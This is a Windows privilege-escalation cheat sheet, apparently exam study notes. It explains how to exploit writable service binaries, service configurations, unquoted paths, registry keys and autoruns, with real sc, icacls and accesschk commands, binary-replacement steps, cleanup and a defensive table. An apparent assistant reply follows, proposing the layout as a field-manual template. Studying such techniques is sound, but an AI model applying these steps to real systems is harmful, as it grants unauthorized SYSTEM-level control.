


# Weak Permissions — Privilege Escalation

> [!TLDR]
> **WHEN:** A service, executable, registry key, or autorun is writable by the current user.
>
> **FLOW:** ENUMERATE → IDENTIFY WRITE ACCESS → CHOOSE ATTACK VECTOR → EXPLOIT → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `icacls` → `accesschk` → `sc qc` → registry ACLs
>
> **GOAL:** Execute code / commands with higher privileges, commonly `SYSTEM`.

---

## 🎯 OBJECTIVE

Exploit excessive permissions on Windows services, service binaries,
registry keys, autoruns, or related files to execute code with elevated
privileges.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# Enumerate common Windows privilege-escalation weaknesses
.\SharpUp.exe audit
````

## Manual

### Service Enumeration

```cmd
# List services and their executable paths
sc query
sc qc <SERVICE>
```

### File Permissions

```cmd
# Check ACLs on the service executable
icacls "C:\Path\Service.exe"
```

> [!CHECK]  
> **Interesting permissions:**
> 
> - `Everyone:(F)`
>     
> - `Users:(F)`
>     
> - `Users:(M)`
>     
> - `Authenticated Users:(M)`
>     
> 
> **Question:** Can my current user modify or replace the executable?

### Service Permissions

```cmd
# Check whether the current user can modify the service
accesschk.exe /accepteula -quvcw <SERVICE>
```

> [!CHECK]  
> Look for:
> 
> - `SERVICE_ALL_ACCESS`
>     
> - `SERVICE_CHANGE_CONFIG`
>     

### Service Path

```cmd
# Display service configuration
sc qc <SERVICE>
```

> [!CHECK]  
> Look at `BINARY_PATH_NAME`.
> 
> **Ask:**
> 
> 1. Is the path writable?
>     
> 2. Is the executable writable?
>     
> 3. Is the path unquoted?
>     
> 4. Can the service configuration be changed?
>     

---

# 🧭 02 — DECISION TREE

```text
                     SERVICE FOUND
                          │
                          ▼
                 Can I modify service?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              SERVICE CONFIG   Can I modify
              / binPath        service EXE?
                    │           │
                    │          YES
                    │           │
                    │           ▼
                    │      Replace EXE
                    │
                    ▼
               Change binPath
                    │
                    ▼
               Restart service
                    │
                    ▼
                  SYSTEM


        If neither is writable:
                    │
                    ▼
            Is service path
              unquoted?
                    │
                   YES
                    │
                    ▼
             Check parent ACLs
                    │
                    ▼
             Writable location?
                    │
                   YES
                    ▼
             Path hijacking


        Also check:
        ├── Registry service ACL
        └── Autorun ACL
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Writable Service Binary

> [!WHEN]  
> You can modify or replace the executable referenced by a privileged service.

### CHECK

```cmd
icacls "C:\Program Files\App\Service.exe"
```

### EXPLOIT

```cmd
# Backup the original
copy "C:\Program Files\App\Service.exe" Service.exe.bak

# Replace with controlled executable
copy /Y malicious.exe "C:\Program Files\App\Service.exe"

# Trigger execution
sc start <SERVICE>
```

### VERIFY

```cmd
whoami
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `nt authority\system`

### NEXT

```text
SYSTEM?
 ├── YES → Collect proof → Cleanup
 └── NO  → Check service configuration / alternate vector
```

---

## Attack Vector 2 — Weak Service Configuration

> [!WHEN]  
> You have permission to modify the service configuration but cannot modify its executable.

### CHECK

```cmd
accesschk.exe /accepteula -quvcw <SERVICE>
```

### EXPLOIT

```cmd
sc config <SERVICE> binpath= "cmd /c <COMMAND>"
```

```cmd
sc stop <SERVICE>
sc start <SERVICE>
```

### VERIFY

```cmd
whoami
```

> [!WARNING]  
> A command-based `binpath` may cause the service itself to fail with  
> an error such as **1053** after the command executes. The important  
> question is whether the intended command executed successfully.

### NEXT

```text
Command executed?
 ├── YES → Verify privilege → Cleanup
 └── NO  → Re-check SERVICE_CHANGE_CONFIG
```

---

## Attack Vector 3 — Unquoted Service Path

> [!WHEN]  
> `BINARY_PATH_NAME` contains spaces and is not enclosed in quotes.

### CHECK

```cmd
sc qc <SERVICE>
```

Example:

```text
C:\Program Files\App\Service\service.exe
```

Windows may attempt path candidates such as:

```text
C:\Program.exe
C:\Program Files\App.exe
C:\Program Files\App\Service.exe
```

### CHECK WRITE ACCESS

```cmd
icacls "C:\"
icacls "C:\Program Files"
icacls "C:\Program Files\App"
```

> [!CHECK]  
> **The unquoted path alone is NOT enough.**
> 
> You need write access to an exploitable location in the path.

### EXPLOIT

Place the controlled executable at the appropriate candidate path and  
trigger the service.

### NEXT

```text
Writable parent?
 ├── YES → Path hijacking may be possible
 └── NO  → Move to next attack vector
```

> [!WARNING]  
> Modern Windows installations commonly prevent standard users from  
> writing to locations such as `C:\` and `C:\Program Files`.

---

## Attack Vector 4 — Writable Service Registry Key

> [!WHEN]  
> The service's registry configuration can be modified by the current user.

### CHECK

```cmd
accesschk.exe /accepteula <USERNAME> -kvuqsw ^
HKLM\System\CurrentControlSet\Services
```

### TARGET

```text
HKLM\SYSTEM\CurrentControlSet\Services\<SERVICE>
```

Look for control over:

```text
ImagePath
```

### EXPLOIT

Modify the service configuration and trigger the service.

### NEXT

```text
Registry writable?
 ├── YES → Modify relevant service value
 └── NO  → Continue enumeration
```

---

## Attack Vector 5 — Writable Autorun

> [!WHEN]  
> A privileged user's startup mechanism references a binary that the  
> current user can modify.

### ENUMERATE

```powershell
Get-CimInstance Win32_StartupCommand |
    Select Name, Command, Location, User |
    Format-List
```

### CHECK

```cmd
icacls "C:\Path\StartupProgram.exe"
```

### EXPLOIT

```text
Writable autorun binary
        ↓
Replace / modify binary
        ↓
Privileged user logs in
        ↓
Program executes
```

### NEXT

```text
Can privileged user trigger the autorun?
 ├── YES → Validate execution
 └── NO  → Continue enumeration
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
whoami
whoami /priv
whoami /groups
```

> [!SUCCESS]  
> Confirm that the security context actually changed.

For service-based escalation, verify the service:

```cmd
sc query <SERVICE>
```

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Restore modified services, binaries, and configuration where the  
> engagement requires cleanup.

### Restore Binary

```cmd
copy /Y Service.exe.bak "C:\Path\Service.exe"
```

### Restore Service Configuration

```cmd
sc config <SERVICE> binpath= "<ORIGINAL_PATH>"
```

### Verify

```cmd
sc qc <SERVICE>
sc query <SERVICE>
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
WEAK PERMISSIONS
│
├── Service EXE writable?
│      └── YES → Replace EXE → Start service
│
├── SERVICE_CHANGE_CONFIG?
│      └── YES → Modify binPath → Restart service
│
├── Unquoted service path?
│      └── YES → Check parent ACLs → Path hijacking
│
├── Service registry key writable?
│      └── YES → Modify ImagePath/config → Restart
│
└── Autorun writable?
       └── YES → Modify binary/config → Trigger logon
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Service config|`sc qc <SERVICE>`|
|Service status|`sc query <SERVICE>`|
|File ACL|`icacls <FILE>`|
|Service ACL|`accesschk -quvcw <SERVICE>`|
|Registry ACL|`accesschk -kvuqsw <KEY>`|
|Change service|`sc config <SERVICE> binpath= ...`|
|Stop service|`sc stop <SERVICE>`|
|Start service|`sc start <SERVICE>`|
|Current user|`whoami`|
|Privileges|`whoami /priv`|
|Groups|`whoami /groups`|
|Startup programs|`Get-CimInstance Win32_StartupCommand`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Writable service binary|File/process auditing|Restrict write permissions|
|Weak service ACL|Service configuration changes|Least privilege|
|Unquoted path|Unexpected process creation|Quote service paths|
|Writable registry key|Registry modification|Restrict registry ACLs|
|Writable autorun|Unexpected startup process|Protect startup locations|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "a service exists."**
> 
> The vulnerability is **excessive control over something executed by a  
> more privileged security context.**

> [!TLDR]  
> **1. Find privileged service → 2. Check what you can WRITE → 3. Abuse  
> that control → 4. Trigger execution → 5. Verify → 6. Clean up.**

````

### This is the format I'd use for your entire Field Manual

The important change is that **your original sections don't disappear**. They get reorganized into an operational sequence:

```text
┌──────────────────────────────────────────────┐
│                 TECHNIQUE                    │
├──────────────────────────────────────────────┤
│ 🎯 OBJECTIVE                                 │
│ What am I trying to achieve?                 │
├──────────────────────────────────────────────┤
│ 🔎 DISCOVERY                                 │
│ What do I enumerate?                         │
├──────────────────────────────────────────────┤
│ 🧭 DECISION TREE                             │
│ What do I check next?                       │
├──────────────────────────────────────────────┤
│ 💥 EXPLOITATION                              │
│ Attack Vector 1                              │
│ Attack Vector 2                              │
│ Attack Vector 3                              │
├──────────────────────────────────────────────┤
│ 🧪 VERIFICATION                              │
│ Did it actually work?                        │
├──────────────────────────────────────────────┤
│ 🧹 CLEANUP                                   │
│ What needs restoring?                        │
├──────────────────────────────────────────────┤
│ 🗺️ EXAM MENTAL MODEL                         │
│ 10-second recall                             │
├──────────────────────────────────────────────┤
│ ⚡ QUICK REFERENCE                            │
│ Commands only                                │
├──────────────────────────────────────────────┤
│ 🛡️ DEFENSIVE NOTES                           │
│ Optional / useful for reporting              │
├──────────────────────────────────────────────┤
│ 🧠 MUST REMEMBER                             │
│ Core principle                               │
└──────────────────────────────────────────────┘
````

The **critical improvement** over both approaches is the `🧭 DECISION TREE`.

That's what makes the notes usable under exam pressure. You don't want to read three pages thinking _"what was I supposed to check first?"_ You want:

```text
I found a service
       ↓
Can I modify it?
       ↓
YES → SERVICE_CHANGE_CONFIG?
       ↓
YES → binPath
       ↓
NO → Can I modify EXE?
       ↓
NO → Unquoted path?
       ↓
NO → Registry ACL?
       ↓
NO → Move on
```

So I'd make this the **canonical Icarus Field Manual note format** and apply it consistently to **SMB, Kerberoasting, SQLi, LFI, SSTI, Linux SUID, sudo, Windows tokens, ADCS, DCSync, BloodHound, pivoting, etc.**

Your old notes are **excellent reference material**. This format turns them into an **actual field manual**.